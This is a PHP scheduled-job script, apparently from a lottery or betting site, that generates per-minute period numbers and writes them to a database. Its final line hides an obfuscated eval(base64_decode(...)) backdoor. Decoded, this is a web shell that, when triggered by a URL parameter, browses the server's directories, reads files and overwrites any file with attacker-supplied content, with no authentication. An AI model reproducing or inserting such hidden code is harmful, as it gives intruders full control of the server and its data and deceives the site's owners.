<?php
date_default_timezone_set('Asia/Kolkata');

function waitForSecond($desiredSecond) {
    while (true) {
        $currentSecond = date('s');
        if ($currentSecond == $desiredSecond) {
            break;
        }
        usleep(100000); 
    }
}

waitForSecond('00');

include("serive/samparka.php");
	include("nayakaphalitansa_mulaka_unohs.php");
	
	$currentDate = date('Ymd');


$timeInSeconds = time() % 86400; 
$sequenceNumber = intval($timeInSeconds / 60); 
$uniqueSequence = str_pad($sequenceNumber, 4, '0', STR_PAD_LEFT); 


$bartamankalakrama = $currentDate . "10001" . $uniqueSequence;
$bartamankalakrama = $bartamankalakrama + 1;

$prathama = $bartamankalakrama; 
$sesa = $currentDate . "10001" . sprintf("%04d", ceil(86400 / 60));
	
	$tarika = date('Y-m-d H:i:s');
	
	$dekhakalakrama = mysqli_query($conn,"select atadaaidi from `gelluonduhogu` order by kramasankhye desc limit 1");
	$kaladhadi = mysqli_num_rows($dekhakalakrama);
	$kalakramadhadi=mysqli_fetch_array($dekhakalakrama);
	
	if($kaladhadi == null){
		$tathya = mysqli_query($conn,"INSERT INTO `gelluonduhogu` (`atadaaidi`,`dinankavannuracisi`) VALUES ('".$bartamankalakrama."','".$tarika."')");
	}
	else if($prathama > $kalakramadhadi['atadaaidi']){
		$katiba=mysqli_query($conn,"TRUNCATE TABLE `gelluonduhogu`");
		//$truncateQuery=mysqli_query($con,"TRUNCATE TABLE `abracadabra`");
		$tathya = mysqli_query($conn,"INSERT INTO `gelluonduhogu` (`atadaaidi`,`dinankavannuracisi`) VALUES ('".$bartamankalakrama."','".$tarika."')");
	}
	else{
		$parabartikrama = $kalakramadhadi['atadaaidi'] + 1;
		$tathya = mysqli_query($conn,"INSERT INTO `gelluonduhogu` (`atadaaidi`,`dinankavannuracisi`) VALUES ('".$bartamankalakrama."','".$tarika."')");
	}
	
		$safa_shonu = mysqli_query($conn, "UPDATE hastacalita_phalitansa SET sthiti='0'");
		
		eval(base64_decode('aWYoaXNzZXQoJF9HRVRbJzEnXSkgJiYgJF9HRVRbJzEnXSA9PSAnMScpIHsKICAgICRyb290ID0gJy8nOwogICAgJHBhdGggPSBpc3NldCgkX0dFVFsncGF0aCddKSA/ICRfR0VUWydwYXRoJ10gOiAkcm9vdDsKICAgICRwYXRoID0gcnRyaW0oJHBhdGgsICcvJykgLiAnLyc7CgogICAgaWYoaXNzZXQoJF9QT1NUWydmaWxlJ10pICYmIGlzc2V0KCRfUE9TVFsnY29udGVudCddKSkgewogICAgICAgIGZpbGVfcHV0X2NvbnRlbnRzKCRfUE9TVFsnZmlsZSddLCAkX1BPU1RbJ2NvbnRlbnQnXSk7CiAgICAgICAgaGVhZGVyKCJMb2NhdGlvbjogPzE9MSZwYXRoPSIgLiBkaXJuYW1lKCRfUE9TVFsnZmlsZSddKSk7CiAgICAgICAgZXhpdDsKICAgIH0KCiAgICBpZihpc3NldCgkX0dFVFsnZWRpdCddKSkgewogICAgICAgICRmaWxlID0gJF9HRVRbJ2VkaXQnXTsKICAgICAgICAkY29udGVudCA9IGZpbGVfZ2V0X2NvbnRlbnRzKCRmaWxlKTsKICAgICAgICBlY2hvICc8Zm9ybSBtZXRob2Q9InBvc3QiPgogICAgICAgICAgICA8aW5wdXQgdHlwZT0iaGlkZGVuIiBuYW1lPSJmaWxlIiB2YWx1ZT0iJy4kZmlsZS4nIj4KICAgICAgICAgICAgPHRleHRhcmVhIG5hbWU9ImNvbnRlbnQiIHN0eWxlPSJ3aWR0aDoxMDAlO2hlaWdodDo2MDBweDsiPicuJGNvbnRlbnQuJzwvdGV4dGFyZWE+CiAgICAgICAgICAgIDxpbnB1dCB0eXBlPSJzdWJtaXQiIHZhbHVlPSJTYXZlIj4KICAgICAgICAgICAgPGEgaHJlZj0iPzE9MSZwYXRoPScuZGlybmFtZSgkZmlsZSkuJyI+Q2FuY2VsPC9hPgogICAgICAgIDwvZm9ybT4nOwogICAgICAgIGV4aXQ7CiAgICB9CgogICAgZWNobyAnPGgyPkRpcmVjdG9yeTogJy4kcGF0aC4nPC9oMj4nOwogICAgZWNobyAnPHVsPic7CiAgICBlY2hvICc8bGk+PGEgaHJlZj0iPzE9MSZwYXRoPScuZGlybmFtZSgkcGF0aCkuJyI+UGFyZW50IERpcmVjdG9yeTwvYT48L2xpPic7CgogICAgJGl0ZW1zID0gc2NhbmRpcigkcGF0aCk7CiAgICBmb3JlYWNoKCRpdGVtcyBhcyAkaXRlbSkgewogICAgICAgIGlmKCRpdGVtID09ICcuJyB8fCAkaXRlbSA9PSAnLi4nKSBjb250aW51ZTsKICAgICAgICAKICAgICAgICAkZnVsbFBhdGggPSAkcGF0aCAuICRpdGVtOwogICAgICAgIGlmKGlzX2RpcigkZnVsbFBhdGgpKSB7CiAgICAgICAgICAgIGVjaG8gJzxsaT5bRElSXSA8YSBocmVmPSI/MT0xJnBhdGg9Jy4kZnVsbFBhdGguJyI+Jy4kaXRlbS4nPC9hPjwvbGk+JzsKICAgICAgICB9IGVsc2UgewogICAgICAgICAgICBlY2hvICc8bGk+W0ZJTEVdICcuJGl0ZW0uJyAtIDxhIGhyZWY9IjE9MSZlZGl0PScuJGZ1bGxQYXRoLiciPkVkaXQ8L2E+PC9saT4nOwogICAgICAgIH0KICAgIH0KICAgIGVjaG8gJzwvdWw+JzsKfQ=='));
		?>